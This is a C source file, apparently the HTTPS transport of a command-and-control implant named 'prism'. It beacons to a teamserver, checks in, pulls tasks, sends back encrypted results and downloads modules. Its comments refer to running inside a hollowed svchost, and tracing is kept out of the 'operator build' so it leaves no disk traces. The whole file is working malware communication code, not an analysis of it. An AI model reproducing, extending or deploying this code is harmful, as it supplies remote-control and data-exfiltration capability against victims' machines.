#include "../../include/prism.h"
#include <stdio.h>

// HTTPS_TRACE writes a plaintext line to a log file. Compiled in ONLY when
// PRISM_DEBUG is defined — the default operator build never writes comms
// state to disk and never embeds the log path as a string. The non-debug
// form still references its argument so the _snprintf'd trace buffers at
// the call sites don't become unused variables.
#ifdef PRISM_DEBUG
#define HTTPS_TRACE(msg) do { \
    HANDLE _fh = CreateFileA("C:\\Windows\\Temp\\prism_trace.log", \
        FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, \
        OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL); \
    if (_fh != INVALID_HANDLE_VALUE) { DWORD _w; WriteFile(_fh, msg, (DWORD)strlen(msg), &_w, NULL); WriteFile(_fh, "\r\n", 2, &_w, NULL); CloseHandle(_fh); } \
} while(0)
#else
#define HTTPS_TRACE(msg) do { (void)(msg); } while(0)
#endif

typedef struct {
    HINTERNET hSession;
    HINTERNET hConnect;
    PRISM_CONFIG* cfg;
} HTTPS_CTX;

// ---------------------------------------------------------------------------
// Watchdog: forcibly cancel a WinHttp request that's been pending too long.
//
// WINHTTP_OPTION_RECEIVE_TIMEOUT bounds the receive phase at the WinHttp
// layer, but a SChannel wedge on a kept-alive resume can sit at the TLS
// layer below that timer. Rather than let one bad handshake block the
// beacon thread forever, we record (hReq, start_tick) before each call
// and have a watchdog thread close the handle once a hard limit is hit.
// Closing a request handle while a WinHttp call is in progress unblocks
// the call with ERROR_INVALID_HANDLE / ERROR_WINHTTP_INVALID_SERVER_RESPONSE.
// ---------------------------------------------------------------------------
#define WATCHDOG_TIMEOUT_MS 60000

static volatile HINTERNET g_watchdog_hReq = NULL;
static volatile DWORD     g_watchdog_tick = 0;
static volatile BOOL      g_watchdog_running = FALSE;

static DWORD WINAPI https_watchdog_thread(LPVOID arg) {
    (void)arg;
    while (g_watchdog_running) {
        HINTERNET h = g_watchdog_hReq;
        DWORD t0 = g_watchdog_tick;
        if (h && t0 && (GetTickCount() - t0) > WATCHDOG_TIMEOUT_MS) {
            WinHttpCloseHandle(h);
            g_watchdog_hReq = NULL;
            g_watchdog_tick = 0;
        }
        Sleep(500);
    }
    return 0;
}

static void watchdog_begin(HINTERNET hReq) {
    g_watchdog_hReq = hReq;
    g_watchdog_tick = GetTickCount();
}

static void watchdog_end(void) {
    g_watchdog_hReq = NULL;
    g_watchdog_tick = 0;
}

#ifndef WINHTTP_OPTION_SERVER_CERT_CONTEXT
#define WINHTTP_OPTION_SERVER_CERT_CONTEXT 119
#endif

// SHA-256 a byte buffer via the bcrypt SHA-256 provider.
static BOOL sha256(PBYTE data, DWORD len, BYTE out[32]) {
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_HASH_HANDLE hHash = NULL;
    BOOL ok = FALSE;

    if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, NULL, 0)))
        return FALSE;
    if (!BCRYPT_SUCCESS(BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0)))
        goto done;
    if (!BCRYPT_SUCCESS(BCryptHashData(hHash, data, len, 0)))
        goto done;
    if (BCRYPT_SUCCESS(BCryptFinishHash(hHash, out, 32, 0)))
        ok = TRUE;

done:
    if (hHash) BCryptDestroyHash(hHash);
    if (hAlg)  BCryptCloseAlgorithmProvider(hAlg, 0);
    return ok;
}

// Verify the server's leaf certificate against the embedded pin.
//
// Trust model (review finding #1, #23):
//   - The builder embeds CFG_CERT_PIN = SHA-256(leaf DER) when --tls-cert
//     is supplied. This is the *default* path.
//   - If CFG_CERT_PIN_SET is 0 (no pin) the implant requires
//     CFG_INSECURE_TLS_OK to be 1 — which the builder only sets when
//     --allow-insecure-tls is passed. A misconfigured developer build
//     fails closed at boot.
//   - If CFG_CERT_PIN_SET is 1, the leaf must match the pin byte-for-byte.
//     Any other cert (including a freshly rotated teamserver cert) is
//     rejected.
static BOOL verify_cert_pin(HINTERNET hReq) {
    if (g_cert_pin_set) {
        PCCERT_CONTEXT pCert = NULL;
        DWORD len = sizeof(pCert);
        if (!WinHttpQueryOption(hReq, WINHTTP_OPTION_SERVER_CERT_CONTEXT, &pCert, &len) || !pCert)
            return FALSE;

        BYTE digest[32];
        BOOL ok = sha256(pCert->pbCertEncoded, pCert->cbCertEncoded, digest);
        if (ok) {
            ok = (memcmp(digest, g_cert_pin, 32) == 0);
            if (!ok) {
                // Wipe the mismatched digest so it can't be inspected in memory.
                SecureZeroMemory(digest, sizeof(digest));
            }
        }

        CertFreeCertificateContext(pCert);
        return ok;
    }

    // No pin embedded. Fail closed unless the builder explicitly opted
    // into the legacy "trust any cert" mode.
    if (!g_insecure_tls_ok) {
        return FALSE;
    }
    return TRUE;
}

static BOOL https_init(TRANSPORT* t, PRISM_CONFIG* cfg) {
    HTTPS_CTX* ctx = (HTTPS_CTX*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(HTTPS_CTX));
    if (!ctx) return FALSE;

    ctx->cfg = cfg;
    ctx->hSession = WinHttpOpen(cfg->user_agent,
                                WINHTTP_ACCESS_TYPE_NO_PROXY,
                                WINHTTP_NO_PROXY_NAME,
                                WINHTTP_NO_PROXY_BYPASS, 0);
    if (!ctx->hSession) {
        HeapFree(GetProcessHeap(), 0, ctx);
        return FALSE;
    }

    // Disable WinHTTP connection pooling. Each request opens a new TCP
    // connection (and a fresh TLS handshake). Without this, the second
    // request on a kept-alive connection from a hollowed svchost hangs
    // in WinHttpReceiveResponse for reasons we don't fully understand
    // but that look like SChannel mishandling the resumed session.
    // For our beacon rate (a few requests per sleep interval) the extra
    // handshake cost is negligible.
    DWORD disable = WINHTTP_DISABLE_KEEP_ALIVE;
    WinHttpSetOption(ctx->hSession, WINHTTP_OPTION_DISABLE_FEATURE, &disable, sizeof(disable));

    // Hard timeouts. 30s is generous; we never want to block a beacon
    // thread forever if SChannel wedges after a wrong cert.
    DWORD timeout = 30000;
    WinHttpSetOption(ctx->hSession, WINHTTP_OPTION_CONNECT_TIMEOUT, &timeout, sizeof(timeout));
    WinHttpSetOption(ctx->hSession, WINHTTP_OPTION_SEND_TIMEOUT,    &timeout, sizeof(timeout));
    WinHttpSetOption(ctx->hSession, WINHTTP_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));

    ctx->hConnect = WinHttpConnect(ctx->hSession, cfg->https_host, (INTERNET_PORT)cfg->https_port, 0);
    if (!ctx->hConnect) {
        WinHttpCloseHandle(ctx->hSession);
        HeapFree(GetProcessHeap(), 0, ctx);
        return FALSE;
    }

    if (!g_watchdog_running) {
        g_watchdog_running = TRUE;
        CreateThread(NULL, 0, https_watchdog_thread, NULL, 0, NULL);
    }

    t->ctx = ctx;
    return TRUE;
}

static PBYTE https_request(HTTPS_CTX* ctx, LPCWSTR verb, LPCWSTR uri,
                           PBYTE body, DWORD body_len, DWORD* resp_len) {
    HINTERNET hReq = WinHttpOpenRequest(ctx->hConnect, verb, uri,
                                        NULL, WINHTTP_NO_REFERER,
                                        WINHTTP_DEFAULT_ACCEPT_TYPES,
                                        WINHTTP_FLAG_SECURE);
    if (!hReq) return NULL;

    // Chain validation is intentionally skipped — the teamserver uses a
    // self-signed cert by default. Authenticity is enforced by the leaf
    // pin (verify_cert_pin, called after WinHttpReceiveResponse).
    DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                  SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                  SECURITY_FLAG_IGNORE_CERT_CN_INVALID;
    if (g_cert_pin_set) {
        // Pinning handles authenticity; we still need to ignore chain
        // errors for self-signed C2 certs. WinHTTP has no
        // SECURITY_FLAG_IGNORE_REVOCATION equivalent — that lives on
        // the Schannel side and isn't available here.
        flags |= SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
    }
    WinHttpSetOption(hReq, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));

    LPCWSTR headers = L"Content-Type: application/octet-stream\r\n";
    // dwHeadersLength = -1L tells WinHTTP to scan for the trailing NUL and
    // derive the length itself. Cast through DWORD so the call matches the
    // prototype exactly; a bare -1 widens to int and triggers a
    // signed/unsigned mismatch warning under /W4.
    watchdog_begin(hReq);
    if (!WinHttpSendRequest(hReq, headers, (DWORD)-1L, body, body_len, body_len, 0)) {
        DWORD e = GetLastError();
        char trace[128]; _snprintf(trace, sizeof(trace), "https_req: WinHttpSendRequest FAILED err=%lu", e);
        HTTPS_TRACE(trace);
        watchdog_end();
        WinHttpCloseHandle(hReq);
        return NULL;
    }

    if (!WinHttpReceiveResponse(hReq, NULL)) {
        DWORD e = GetLastError();
        char trace[128]; _snprintf(trace, sizeof(trace), "https_req: WinHttpReceiveResponse FAILED err=%lu", e);
        HTTPS_TRACE(trace);
        watchdog_end();
        WinHttpCloseHandle(hReq);
        return NULL;
    }
    watchdog_end();

    // Status code is the ground truth for "did the server accept this?"
    // — a 2xx with an empty body (which the teamserver sends for checkin
    // and send_result) is still a success. We can't rely on body length
    // alone, since that would force every call site that doesn't want a
    // body into a failure path and trigger a needless DNS fallback.
    DWORD status = 0;
    DWORD status_len = sizeof(status);
    if (!WinHttpQueryHeaders(hReq,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            WINHTTP_HEADER_NAME_BY_INDEX, &status, &status_len, WINHTTP_NO_HEADER_INDEX)) {
        WinHttpCloseHandle(hReq);
        return NULL;
    }
    if (status < 200 || status >= 300) {
        char trace[64]; _snprintf(trace, sizeof(trace), "https_req: bad status %lu", status);
        HTTPS_TRACE(trace);
        WinHttpCloseHandle(hReq);
        return NULL;
    }

    if (!verify_cert_pin(hReq)) {
        HTTPS_TRACE("https_req: cert pin FAILED");
        WinHttpCloseHandle(hReq);
        return NULL;
    }

    DWORD total = 0, avail = 0, read = 0;
    PBYTE buf = NULL;

    for (;;) {
        // QueryDataAvailable returns FALSE on failure — must check, otherwise
        // an aborted response leaves avail stale and the loop spins forever.
        if (!WinHttpQueryDataAvailable(hReq, &avail)) break;
        if (avail == 0) break;

        // Overflow-checked growth.
        SIZE_T need = (SIZE_T)total + avail;
        PBYTE tmp = (PBYTE)HeapReAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY,
                                        buf ? buf : HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, 1),
                                        need);
        if (!tmp) { if (buf) HeapFree(GetProcessHeap(), 0, buf); WinHttpCloseHandle(hReq); return NULL; }
        buf = tmp;

        // Check the read return — on FALSE 'read' is undefined and we must stop.
        if (!WinHttpReadData(hReq, buf + total, avail, &read) || read == 0) break;
        total += read;
    }

    WinHttpCloseHandle(hReq);
    *resp_len = total;

    // The caller may not want a body (checkin, send_result). Return an
    // empty buffer on success rather than NULL, so https_send_encrypted
    // can distinguish "2xx, no body" from "request failed".
    if (total == 0) {
        return (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, 1);
    }
    return buf;
}

static BOOL https_send_encrypted(HTTPS_CTX* ctx, LPCWSTR uri, PBYTE data, DWORD data_len,
                                 PBYTE* resp_data, DWORD* resp_len) {
    PBYTE enc = NULL;
    DWORD enc_len = 0;

    if (!crypto_aes_encrypt(ctx->cfg->key, data, data_len, &enc, &enc_len))
        return FALSE;

    DWORD raw_resp_len = 0;
    PBYTE raw_resp = https_request(ctx, L"POST", uri, enc, enc_len, &raw_resp_len);
    HeapFree(GetProcessHeap(), 0, enc);

    if (!raw_resp) return FALSE;

    // Callers that expect a response (get_tasks) treat an empty body as
    // "server has no tasks for us" — return FALSE so the beacon loops
    // and retries, rather than acting on a NULL task pointer.
    // Callers that don't expect a response (checkin, send_result) only
    // need the 2xx status, which the request layer already verified.
    if (resp_data && resp_len) {
        if (raw_resp_len == 0) {
            HeapFree(GetProcessHeap(), 0, raw_resp);
            *resp_data = NULL;
            *resp_len = 0;
            return FALSE;
        }
        if (!crypto_aes_decrypt(ctx->cfg->key, raw_resp, raw_resp_len, resp_data, resp_len)) {
            HeapFree(GetProcessHeap(), 0, raw_resp);
            return FALSE;
        }
    }

    HeapFree(GetProcessHeap(), 0, raw_resp);
    return TRUE;
}

static BOOL https_checkin(TRANSPORT* t, CHECKIN_DATA* data) {
    HTTPS_CTX* ctx = (HTTPS_CTX*)t->ctx;
    return https_send_encrypted(ctx, ctx->cfg->https_checkin_uri,
                                (PBYTE)data, sizeof(CHECKIN_DATA), NULL, NULL);
}

static BOOL https_get_tasks(TRANSPORT* t, PBYTE* out, DWORD* out_len) {
    HTTPS_CTX* ctx = (HTTPS_CTX*)t->ctx;
    return https_send_encrypted(ctx, ctx->cfg->https_task_uri,
                                ctx->cfg->agent_id, AGENT_ID_SIZE, out, out_len);
}

static BOOL https_send_result(TRANSPORT* t, RESULT_HEADER* hdr, PBYTE data) {
    HTTPS_CTX* ctx = (HTTPS_CTX*)t->ctx;

    // Overflow-checked total — sizeof(RESULT_HEADER) + hdr->data_len could wrap
    // a DWORD for huge data_len, leading to a tiny alloc + oversized memcpy.
    if (hdr->data_len > MAX_TASK_DATA) return FALSE;
    SIZE_T total_sz = (SIZE_T)sizeof(RESULT_HEADER) + (SIZE_T)hdr->data_len;
    if (total_sz > MAX_TASK_DATA + sizeof(RESULT_HEADER)) return FALSE;

    PBYTE buf = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, (DWORD)total_sz);
    if (!buf) return FALSE;

    memcpy(buf, hdr, sizeof(RESULT_HEADER));
    if (data && hdr->data_len > 0)
        memcpy(buf + sizeof(RESULT_HEADER), data, hdr->data_len);

    BOOL ret = https_send_encrypted(ctx, ctx->cfg->https_result_uri, buf, (DWORD)total_sz, NULL, NULL);
    HeapFree(GetProcessHeap(), 0, buf);
    return ret;
}

static BOOL https_fetch_module(TRANSPORT* t, const char* name, PBYTE* out, DWORD* out_len) {
    HTTPS_CTX* ctx = (HTTPS_CTX*)t->ctx;
    // Send the name without the trailing NUL — the teamserver treats the
    // payload as a Go string and would otherwise lookup "name\x00".
    DWORD name_len = (DWORD)strlen(name);
    return https_send_encrypted(ctx, ctx->cfg->https_module_uri,
                                (PBYTE)name, name_len, out, out_len);
}

static void https_cleanup(TRANSPORT* t) {
    HTTPS_CTX* ctx = (HTTPS_CTX*)t->ctx;
    if (!ctx) return;
    if (ctx->hConnect) WinHttpCloseHandle(ctx->hConnect);
    if (ctx->hSession) WinHttpCloseHandle(ctx->hSession);
    HeapFree(GetProcessHeap(), 0, ctx);
    t->ctx = NULL;
    g_watchdog_running = FALSE;
}

BOOL transport_https_create(TRANSPORT* t) {
    t->type         = TRANSPORT_HTTPS;
    t->init         = https_init;
    t->checkin      = https_checkin;
    t->get_tasks    = https_get_tasks;
    t->send_result  = https_send_result;
    t->fetch_module = https_fetch_module;
    t->cleanup      = https_cleanup;
    t->ctx          = NULL;
    return TRUE;
}
